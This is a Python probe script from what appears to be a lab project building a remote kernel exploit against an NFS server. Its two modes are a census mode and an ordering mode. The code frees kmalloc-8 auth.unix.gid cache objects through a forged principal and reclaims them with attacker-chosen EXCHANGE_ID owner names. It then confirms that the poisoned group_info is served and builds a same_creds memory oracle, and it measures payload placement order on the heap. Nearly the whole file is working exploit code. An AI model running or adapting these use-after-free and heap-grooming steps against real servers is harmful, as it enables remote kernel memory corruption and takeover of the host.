#!/usr/bin/env python3
"""ORACLE-8 probe (CHAIN-ALT): blocked-target memory oracle via a poisoned
auth.unix.gid cache object, and kmalloc-8 payload-placement measurements.

Modes
  census  build one blocked-target victim, read every slot's cr_group_info
          from kcore, census the kmalloc-8 pages (alignment, ngroups, usage,
          contiguous runs), and (if --poison) pick one uid, kfree its cache
          group_info by principal, reclaim it with an 8-byte EXCHANGE_ID owner
          name, prove the cache serves the fake via a later request, then run
          the same_creds oracle positive/negative.
  order   16-chunk LIFO payload test: kfree 16 consecutive kmalloc-8 cache
          objects by principal, allocate 16 x 8-byte owner names, read the
          128-byte window back from kcore and report per-chunk placement.

Instrument (kcore) validates; every *decision* printed as REMOTE is derivable
from the wire only.  Remote-only steps: wire_map (blob), kfree_by_principal,
EXCHANGE_ID reclaim, oracle status.  Lab-only: slot gi reads, usage/ngroups,
page classification, per-chunk content.
"""
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
MODE = sys.argv[3] if len(sys.argv) > 3 else "census"
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("BOOT_ID", "o8%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/o8_%s.jsonl" % os.environ["BOOT_ID"])
os.environ.setdefault("TF_PREFLIGHT", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
for p in (HERE, "/home/lab/nfs2root/experiments",
          "/home/lab/nfs2root/experiments/legacy"):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                       # noqa: E402
import zf_exploit3 as Z                                        # noqa: E402
import chain2 as C2                                            # noqa: E402

K = T.KCX


def P(msg):
    print(msg, flush=True)


def u32(a):
    return struct.unpack_from("<I", K.read(a, 8), 4)[0]


def un(a):
    """(usage, ngroups) at a or None."""
    try:
        raw = K.read(a, 8)
    except Exception:                                          # noqa: BLE001
        return None
    return struct.unpack_from("<iI", raw, 0)


def slot_addrs(sid, n=42):
    sl = K.sess(sid)
    if sl is None:
        return None
    return [K.q(sl + 176 + 8 * i) for i in range(n)]


def census_gis(ch, sid, offmap, blob, ot):
    """all visible slot creds: from the wire blob AND from kcore."""
    wire = {}
    for idx, oj in sorted(offmap.items(), key=lambda kv: kv[1]):
        if oj <= ot:
            continue
        r = T.parse_rec(blob or b"", ot, oj)
        if r and r["gi"] and r["flavor"] == 1:
            wire[idx] = dict(uid=r["uid"], gi=r["gi"], off=oj)
    kc = {}
    sa = slot_addrs(sid)
    if sa:
        for i, a in enumerate(sa):
            r = Z.parse_slot_bytes(K.read(a, C2.SLOT_SIZE))
            if r and r["gi"]:
                kc[i] = dict(uid=r["uid"], gi=r["gi"], slot=a, ng=un(r["gi"]))
    return wire, kc, sa


def report(ch, sid, offmap, blob, ot):
    wire, kc, sa = census_gis(ch, sid, offmap, blob, ot)
    P("[C] mapped=%d wire_creds=%d kc_creds=%d" % (len(offmap), len(wire), len(kc)))
    if not kc:
        P("[!] no kcore slots (KCX.on=%s)" % K.on)
        return wire, kc, sa
    gis = sorted({v["gi"] for v in kc.values()})
    pages = {}
    for g in gis:
        pages.setdefault(g & ~0xFFF, []).append(g)
    al = [g % 64 == 0 for g in gis]
    ngs = {}
    for v in kc.values():
        n = None if v["ng"] is None else v["ng"][1]
        ngs[n] = ngs.get(n, 0) + 1
    P("[C] distinct_gi=%d aligned64=%d/%d ngroups=%s" %
      (len(gis), sum(al), len(gis), dict(sorted(ngs.items(), key=lambda x: str(x)))))
    us = {}
    for v in kc.values():
        u = None if v["ng"] is None else v["ng"][0]
        us[u] = us.get(u, 0) + 1
    P("[C] usage_hist=%s" % dict(sorted(us.items(), key=lambda x: str(x))))
    P("[C] pages=%d %s" % (len(pages), {hex(p): len(v) for p, v in pages.items()}))
    # longest run of consecutive 8-byte leaked gis (step 8)
    best, cur = [], [gis[0]] if gis else []
    for a, b in zip(gis, gis[1:]):
        if b == a + 8:
            cur.append(b)
        else:
            if len(cur) > len(best):
                best = cur
            cur = [b]
    if len(cur) > len(best):
        best = cur
    P("[C] longest_leaked_run=%d %s" % (len(best), [hex(x) for x in best[:3]]))
    # classify the kmalloc-8 page of the first gi: how many slots look like
    # live cache group_infos (usage 1..8, ngroups 0..2)?
    pg = gis[0] & ~0xFFF
    raw = K.read(pg, 0x1000)
    hist = {}
    run = bestrun = 0
    for o in range(0, 0x1000, 8):
        u, n = struct.unpack_from("<iI", raw, o)
        good = 1 <= u <= 8 and 0 <= n <= 2
        hist["gi" if good else ("zero" if raw[o:o + 8] == b"\0" * 8 else "other")] = \
            hist.get("gi" if good else ("zero" if raw[o:o + 8] == b"\0" * 8 else "other"), 0) + 1
        run = run + 1 if good else 0
        bestrun = max(bestrun, run)
    P("[C] page %#x slots: %s best_run_of_gi=%d" % (pg, hist, bestrun))
    T.rec("o8_census", sid=sid.hex(), wire=len(wire), kc=len(kc),
          distinct=len(gis), aligned64=sum(al), ngroups=ngs, usage=us,
          pages={hex(p): len(v) for p, v in pages.items()},
          longest_leaked_run=len(best), page_hist=hist, page_run=bestrun)
    return wire, kc, sa


def exch_name(sock, name, label="name8"):
    st, ost = T.xid(sock, name, label=label)
    T.rec("o8_exch", label=label, name=name.hex(), rpc=st, status=ost)
    return st, ost


def nfree(ch, sid, pairs, addr, label):
    """kfree(addr) via cr_principal.  Uses a mark-proven pair."""
    for (w, t) in pairs:
        try:
            st = T.kfree_via_forge(ch, sid, w, t, addr, label=label)
            return st
        except (Z.Abort, C2.Refuse) as exc:
            P("[!] %s pair %d->%d: %s" % (label, w, t, exc))
    return None


def store_cred(ch, sid, idx, cred):
    q = ch.seqid.get((sid, idx), 2)
    for k in range(6):
        st = ch.cn.sequence(sid, (q + k) & 0xFFFFFFFF, 0, idx,
                            cred=cred, label="recredit")[0]
        if st == Z.E_OK:
            ch.seqid[(sid, idx)] = (q + k + 1) & 0xFFFFFFFF
            return st
    return st


def poison(ch, sid, wire, kc, sa, pairs):
    # target: a slot whose cache gi is kmalloc-8 (ngroups==0), prefer one with
    # a low page offset so a 16-chunk run stays inside the page.
    cands = [(i, v) for i, v in kc.items()
             if v["ng"] and v["ng"][1] == 0 and (v["gi"] & 0xFFF) <= 0xF00]
    if not cands:
        P("[!] no ngroups==0 target")
        return
    tidx, tv = sorted(cands, key=lambda kv: kv[1]["gi"] & 0xFFF)[0]
    A, U, uidA = tv["gi"], tv["uid"], tv["ng"]
    P("[P] target slot=%d uid=%d gi=%#x usage/ng=%s" % (tidx, U, A, uidA))
    rr = [(w, t) for (w, t) in ch.pairs.get(sid, []) if t != tidx and w != tidx]
    P("[P] free pairs available=%d" % len(rr))
    # 1. kfree(A) by principal (remote primitive, no over-release needed)
    st = nfree(ch, sid, rr, A, "freeA")
    P("[P] kfree(%#x) -> %s" % (A, Z.status_name(st) if st is not None else None))
    P("[P] after free: raw=%s page=%s" %
      (K.read(A, 8).hex() if _safe(A) else "unreadable", K.page(A)))
    # 2. reclaim with an 8-byte owner name: usage 0x40000000, ngroups 2
    name0 = struct.pack("<II", 0x40000000, 2)
    NM = Z.Transport(HOST, PORT, {}, "o8nm", timeout=T.RPC_TIMEOUT)
    exch_name(NM, name0, "name0")
    raw = K.read(A, 8) if _safe(A) else b""
    P("[REMOTE] reclaim: read@A==name0 %s raw=%s" % (raw == name0, raw.hex()))
    T.rec("o8_reclaim", A=A, exact=raw == name0, raw=raw.hex())
    # 3. prove the cache serves the fake: request uid=U, read the slot cred
    cred = Z.cred_unix(U, 0, ())
    st = store_cred(ch, sid, tidx, cred)
    r = Z.parse_slot_bytes(K.read(sa[tidx], C2.SLOT_SIZE))
    P("[REMOTE] after AUTH_UNIX(uid=%d): slot gi=%#x (A=%#x match=%s) st=%s"
      % (U, r["gi"], A, r["gi"] == A, Z.status_name(st)))
    now = un(A)
    P("[P] fake usage after get_group_info=%s (was 0x40000000)" % (now,))
    T.rec("o8_serve", uid=U, slot_gi=r["gi"], A=A, match=r["gi"] == A,
          usage=None if now is None else now[0], ngroups=None if now is None else now[1])
    if r["gi"] != A:
        P("[!] cache did not serve the fake; oracle test skipped")
        return
    # 4. oracle through same_creds: G=A (self vs fake) must MATCH; G=B (a
    #    real cache gi with ngroups 0) and uid=U must NOT (ngroups differ).
    B = next((v["gi"] for i, v in kc.items()
              if i != tidx and v["gi"] != A and v["ng"] and v["ng"][1] != 2), None)
    w, t = rr[0]
    pos, stp = T.oracle(ch, sid, w, t, A, U, 0, (), "o8_pos")
    P("[REMOTE] oracle(G=A,uid=%d) match=%s status=%s" % (U, pos, Z.status_name(stp)))
    neg = None
    if B is not None:
        neg, stn = T.oracle(ch, sid, w, t, B, U, 0, (), "o8_negG")
        P("[REMOTE] oracle(G=%#x ngroups=%s,uid=%d) match=%s status=%s"
          % (B, (un(B) or (0, 0))[1], U, neg, Z.status_name(stn)))
    neg2, stn2 = T.oracle(ch, sid, w, t, A, U + 1, 0, (), "o8_negU")
    P("[REMOTE] oracle(G=A,uid=%d!=%d) match=%s status=%s"
      % (U + 1, U, neg2, Z.status_name(stn2)))
    T.rec("o8_oracle", A=A, U=U, pos=pos, negG=neg, negU=neg2,
          st=[Z.status_name(stp), None if neg is None else Z.status_name(stn),
              Z.status_name(stn2)], B=B)
    P("[RESULT] oracle8=%s (pos+negG+negU=%s/%s/%s)"
      % (pos is True and neg is False and neg2 is False, pos, neg, neg2))


def _safe(a):
    try:
        K.read(a, 8)
        return True
    except Exception:                                          # noqa: BLE001
        return False


def order(ch, sid, wire, kc, sa, pairs):
    """16 consecutive kmalloc-8 chunks -> 16 x 8-byte names, check order."""
    gis = sorted({v["gi"] for v in kc.values()})
    # a run of 16 leaked consecutive addresses is unlikely; instead take a
    # leak address A and treat [A,A+0x80) as candidate chunks (kcore-verified
    # in the report, assumed contiguous remotely).
    cand = None
    for g in gis:
        if (g & 0xFFF) <= 0xF00:
            cand = g
            break
    P("[O] window A=%#x (leaked) kc-run=%d" %
      (cand, sum(1 for i in range(16) if _safe(cand + 8 * i))) if cand else "[O] none")
    if cand is None:
        return
    # free the 16 chunks by principal, descending (so head = lowest)
    rr = list(ch.pairs.get(sid, []))
    # lab guard: only free 16 chunks that all look like live cache gis
    okc = all((un(cand + 8 * i) or (0, 99))[1] in (0, 1, 2) for i in range(16))
    P("[O] kcore: 16-chunk window all cache-gi-like=%s" % okc)
    if not okc:
        P("[O] abort: window not a cache-gi run")
        return
    freed = []
    for i in range(15, -1, -1):
        a = cand + 8 * i
        st = nfree(ch, sid, [rr[i % len(rr)]], a, "ord%d" % i)
        freed.append((a, st))
    P("[O] freed: %s" % [(hex(a), s) for a, s in freed])
    # allocate 16 x 8-byte names, ascending
    NM = Z.Transport(HOST, PORT, {}, "o8ord", timeout=T.RPC_TIMEOUT)
    names = []
    for i in range(16):
        nm = struct.pack("<II", 0x11110000 + i, 0xA000 + i)
        names.append(nm)
        exch_name(NM, nm, "ordname%d" % i)
    raw = K.read(cand, 0x80) if _safe(cand) else b""
    got = [raw[8 * i:8 * i + 8] for i in range(16)] if len(raw) == 0x80 else []
    ok = [got[i] == names[i] for i in range(len(got))]
    P("[O] placement: %s" % ("".join("1" if x else "0" for x in ok)))
    P("[O] exact=%d/16  contents=%s" % (sum(ok), [g.hex() for g in got]))
    T.rec("o8_order", A=cand, exact=sum(ok), ok=ok,
          got=[g.hex() for g in got])


def main():
    P("[*] oracle8 mode=%s kc=%s %s:%d" % (MODE, K.on, HOST, PORT))
    ch = T._new_chain()
    try:
        ch.fill96(why="oracle8")
        sid = T.build_victim(ch, None, index=90)
        offmap, blob, info = T.wire_map(ch, sid)
        if offmap is None:
            raise RuntimeError("no wire map: %s" % (info,))
        ch.map_offsets(sid, offmap)
        ot = info.get("anchor_off")
        P("[C] victim sid=%s map=%d anchor=%#x records=%s"
          % (sid.hex(), len(offmap), ot or 0, info.get("records")))
        wire, kc, sa = report(ch, sid, offmap, blob, ot)
        if MODE == "poison" or "--poison" in sys.argv:
            poison(ch, sid, wire, kc, sa, ch.pairs.get(sid, []))
        elif MODE == "order":
            order(ch, sid, wire, kc, sa, ch.pairs.get(sid, []))
    except Exception as exc:                                   # noqa: BLE001
        import traceback
        P("[!] error: %s" % exc)
        traceback.print_exc()
        return 3
    return 0


if __name__ == "__main__":
    sys.exit(main())
